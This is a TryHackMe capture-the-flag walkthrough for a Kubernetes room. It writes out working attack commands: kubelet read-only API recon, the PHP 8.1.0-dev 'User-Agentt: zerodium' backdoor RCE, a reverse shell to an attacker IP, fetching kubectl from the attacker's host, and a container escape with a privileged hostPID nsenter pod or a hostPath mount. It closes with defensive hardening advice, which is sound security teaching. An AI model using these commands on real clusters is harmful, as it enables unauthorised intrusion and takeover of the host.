# Frank and Herby try again.....

![104 Frank and Herby try again.....](../assets/frankandherbytryagain.jpg)

- **Room:** https://tryhackme.com/room/frankandherbytryagain
- **Difficulty:** Medium
- **Duration:** 60 min
- **Type:** CTF — Kubernetes misconfiguration, vulnerable PHP pod, container escape to the host node, user and root flags
- **Creator:** kninja (single-source walkthrough attribution; not verified on the official room card)
- **Official description:** "Frank and Herby still don't know how to use kubernetes correctly."

## Learning objectives

- Perform full-port service enumeration and recognise Kubernetes control-plane and worker-node ports.
- Query the unauthenticated, read-only kubelet API on port 10255 to enumerate pods, namespaces, images, and mounted service-account secrets.
- Exploit the PHP 8.1.0-dev backdoor (`User-Agentt: zerodium...`) for remote code execution inside a pod.
- Distinguish root inside a container from root on the host node.
- Locate Kubernetes service-account material and transfer `kubectl` into a minimal pod with no `curl` or `wget`.
- Enumerate RBAC permissions with `kubectl auth can-i` and recognise cluster-admin-equivalent access.
- Escape to the host with a privileged, `hostPID` pod and `nsenter` into PID 1's mount namespace.
- Use a `hostPath` volume mount as an alternative way to read the host filesystem.

## Tools used

OpenVPN (or AttackBox), Nmap, `curl`, a netcat listener (`nc`, optionally `rlwrap`), the PHP 8.1.0-dev backdoor proof-of-concept / reverse-shell script, PHP itself for file transfer, `kubectl`, and standard Linux commands (`id`, `whoami`, `env`, `ls -la`, `cat`, `chmod`).

## Diagrams

### The attack chain — kubelet recon to host root

```mermaid
flowchart LR
    A[Nmap -p-<br/>Kubernetes ports<br/>+ PHP NodePort] --> B[Kubelet read-only API<br/>10255 /pods]
    B --> C[php-deploy in frankland<br/>vulhub/php:8.1-backdoor]
    C --> D[PHP 8.1 backdoor<br/>User-Agentt: zerodium...]
    D --> E[Root shell<br/>inside the pod]
    E --> F[Transfer kubectl<br/>service-account token]
    F --> G[RBAC check<br/>auth can-i '*' '*' = yes]
    G --> H[Privileged hostPID pod<br/>nsenter PID 1 mount ns]
    H --> I[Host root shell<br/>user.txt + root.txt]
```

*Diagram: unauthenticated kubelet recon identifies the vulnerable pod; the backdoor gives container root, and over-privileged RBAC turns that into host root. Diagram created for this writeup.*

### Container root is not host root — two escape routes

```mermaid
flowchart TD
    A[Root in php-deploy pod] --> B{Can the service account<br/>create pods?}
    B -->|Yes — wildcard RBAC| C[Primary: privileged + hostPID<br/>nsenter --mount=/proc/1/ns/mnt]
    B -->|Yes — wildcard RBAC| D[Alternative: hostPath volume<br/>mount host / at /host]
    C --> E[Shell on the host node<br/>cat /home/herby/user.txt<br/>cat /root/root.txt]
    D --> F[Read host filesystem<br/>cat /host/home/herby/user.txt<br/>cat /host/root/root.txt]
```

*Diagram: both escapes abuse the same root cause — a workload service account that can create pods with host-level access. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP and `<ATTACKER_IP>` with your VPN/AttackBox IP. Only scan targets you are authorised to test.

### 1. Full-port reconnaissance — a Kubernetes node

```bash
nmap -sC -sV -Pn -p- <TARGET_IP>
```

Eight open TCP ports are reported: 22 (SSH), 10250 (kubelet API), 10255 (kubelet read-only API), 10257 (kube-controller-manager), 10259 (kube-scheduler), 16443 (MicroK8s API server), 25000 (MicroK8s cluster agent), and 30679 (a PHP service exposed as a NodePort).

The machine is acting as both control plane and worker node: it runs the cluster components and the workload pods. The interesting entries are the kubelet ports and the high NodePort.

### 2. Unauthenticated kubelet recon on 10255

The authenticated kubelet API on 10250 returns `Unauthorized` without a token, but the deprecated read-only API on 10255 answers without authentication. Its `/metrics` and `/pods` endpoints are exposed:

```bash
curl -s http://<TARGET_IP>:10255/pods
curl -s http://<TARGET_IP>:10255/metrics
```

Parsing the `/pods` JSON shows four pods: `calico-node`, `calico-kube-controllers`, and `coredns` in `kube-system`, plus the workload pod `php-deploy` in the `frankland` namespace. That pod runs a single container from the image `vulhub/php:8.1-backdoor` and has a service account mounted at `/var/run/secrets/kubernetes.io/serviceaccount`.

That is the whole foothold plan in one response: a known-backdoored PHP image, reachable on the NodePort, carrying Kubernetes API credentials.

### 3. PHP 8.1 backdoor — root inside the pod

PHP 8.1.0-dev shipped with a malicious backdoor: a request carrying the header `User-Agentt` (note the double `t`) with a value starting `zerodium` executes the PHP code that follows. A quick proof against the NodePort service:

```bash
curl -s http://<TARGET_IP>:30679/ -H 'User-Agentt: zerodiumsystem("id");'
```

For a proper shell, start a listener and use the public reverse-shell script for this backdoor:

```bash
rlwrap nc -lnvp 4444
python3 revshell_php_8.1.0-dev.py http://<TARGET_IP>:30679 <ATTACKER_IP> 4444
```

The shell lands as root — but only root **inside the container**. The flags live on the host node, so the real challenge is escaping the pod.

```bash
id
whoami
env
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
ls -la /root/
```

The environment holds the Kubernetes service host/port variables, the service-account directory holds the token, namespace, and CA certificate, and `/root/.kube` is present — everything `kubectl` needs to talk to the API as this pod's service account.

### 4. Transferring kubectl into a minimal pod

The pod has no `curl` or `wget` and no internet access, so download a `kubectl` binary on your own machine, serve it over HTTP, and pull it in with PHP:

```bash
# On your machine, in the directory containing kubectl:
php -S 0.0.0.0:8000
```

```bash
# Inside the pod:
php -r "file_put_contents('kubectl', file_get_contents('http://<ATTACKER_IP>:8000/kubectl'));"
chmod +x kubectl
./kubectl get pods
./kubectl get pods -A
./kubectl get ns
```

`kubectl` authenticates with the mounted service-account token and lists the running pods, confirming API access from inside the workload.

### 5. RBAC enumeration — effectively cluster-admin

Check what this service account is allowed to do:

```bash
./kubectl auth can-i create pods
./kubectl auth can-i '*' '*'
```

Both answer `yes`. The wildcard check means the pod's service account has effectively cluster-admin-equivalent permissions — it can create pods with host-level settings in any namespace. No Pod Security Standards / admission policy stops a privileged pod either, so a container escape is only a pod spec away.

### 6. Primary escape — privileged hostPID pod with nsenter

Run a new pod that shares the host PID namespace, runs privileged, and immediately uses `nsenter` to enter the mount namespace of host PID 1 (`init`). Reuse the `vulhub/php:8.1-backdoor` image already present on the node (`imagePullPolicy: IfNotPresent`), since the node cannot pull new images:

```bash
./kubectl run r00t --restart=Never -it --image something --rm --overrides '{"spec":{"hostPID": true, "containers":[{"name":"1","image":"vulhub/php:8.1-backdoor","command":["nsenter","--mount=/proc/1/ns/mnt","--","/bin/bash"],"stdin": true,"tty":true,"imagePullPolicy":"IfNotPresent","securityContext":{"privileged":true}}]}}'
```

Why this works:

- `hostPID: true` makes `/proc/1` the **host's** init process, not the container's.
- `securityContext.privileged: true` grants the container host-level device and namespace access.
- `nsenter --mount=/proc/1/ns/mnt -- /bin/bash` starts a shell inside the host's mount namespace — i.e. on the host filesystem, as host root.

Then read both flags from the host:

```bash
whoami
cat /home/herby/user.txt
cat /root/root.txt
```

### 7. Alternative escape — hostPath volume mount

The same RBAC flaw allows a simpler, file-only escape: create a pod that mounts the host root filesystem at `/host` via a `hostPath` volume. Save this as `escape.yaml` (transfer it the same PHP way as `kubectl` if needed):

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: escape
  namespace: frankland
spec:
  containers:
  - image: vulhub/php:8.1-backdoor
    name: escape
    volumeMounts:
    - mountPath: /host
      name: host
  volumes:
  - hostPath:
      path: /
      type: Directory
    name: host
```

```bash
./kubectl apply -f escape.yaml
./kubectl get pods -n frankland
./kubectl exec -n frankland -it escape -- ls -l /host/home/herby
./kubectl exec -n frankland -it escape -- cat /host/home/herby/user.txt
./kubectl exec -n frankland -it escape -- cat /host/root/root.txt
```

This reads the flags without a host shell, but it proves the same point: anything that can create pods with `hostPath` volumes owns the node.

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | User flag? | Verify in lab — `cat /home/herby/user.txt` from the host shell (or `cat /host/home/herby/user.txt` via the hostPath pod) |
| 1 | Root Flag? | Verify in lab — `cat /root/root.txt` from the host shell (or `cat /host/root/root.txt` via the hostPath pod) |

Note: 2 entries — both flag values are lab-only and are not printed in public walkthroughs, so no values are claimed here; retrieve them with the exact `cat` paths above. Verification: slug `frankandherbytryagain`, Medium, 60 min verified against Bharat's completed-list card, which overrides any differing research metadata. Caveats: creator kninja is single-source walkthrough attribution; the NodePort (30679), pod name suffix, and node name are instance-specific and may differ on a fresh deployment — re-check them with Nmap, the 10255 `/pods` output, and `kubectl get pods -A`; the MicroK8s API port is 16443 (one walkthrough's 16433 is a typo); the escape reuses the locally cached `vulhub/php:8.1-backdoor` image because the pod/node has no internet access for image pulls or package downloads, which is also why `kubectl` must be transferred in manually.

## Key takeaways

- **Disable the kubelet read-only port.** Port 10255 handed out pod names, namespaces, images, and secret mount paths with no authentication — a complete attack roadmap.
- **Never run backdoored or unpinned images.** `vulhub/php:8.1-backdoor` is a deliberately vulnerable training image; in production, pin trusted images and scan them.
- **Container root is not the finish line.** The PHP backdoor gave root in the pod, but the flags required escaping to the node.
- **Service accounts need least privilege.** A web workload that can `create pods` — let alone `*` on `*` — is cluster-admin in disguise. Scope RBAC to exactly what the workload needs, and consider `automountServiceAccountToken: false` when the API is not needed.
- **Block dangerous pod specs at admission.** Privileged containers, `hostPID`, and `hostPath` volumes should be denied by Pod Security Standards (restricted/baseline) or an admission controller for ordinary namespaces.
- **Minimal images slow attackers, they don't stop them.** No `curl`/`wget` only forced a PHP-based `kubectl` transfer.
- **Reuse of cached images matters offline.** `imagePullPolicy: IfNotPresent` with the already-present image made the escape pod start without registry access.
- **Defensive fixes:** turn off `--read-only-port`, authenticate and authorise the kubelet API, patch/replace the PHP image, tighten RBAC, enforce Pod Security Standards, and alert on privileged or host-namespace pod creation.

## Sources

- Official room: https://tryhackme.com/room/frankandherbytryagain
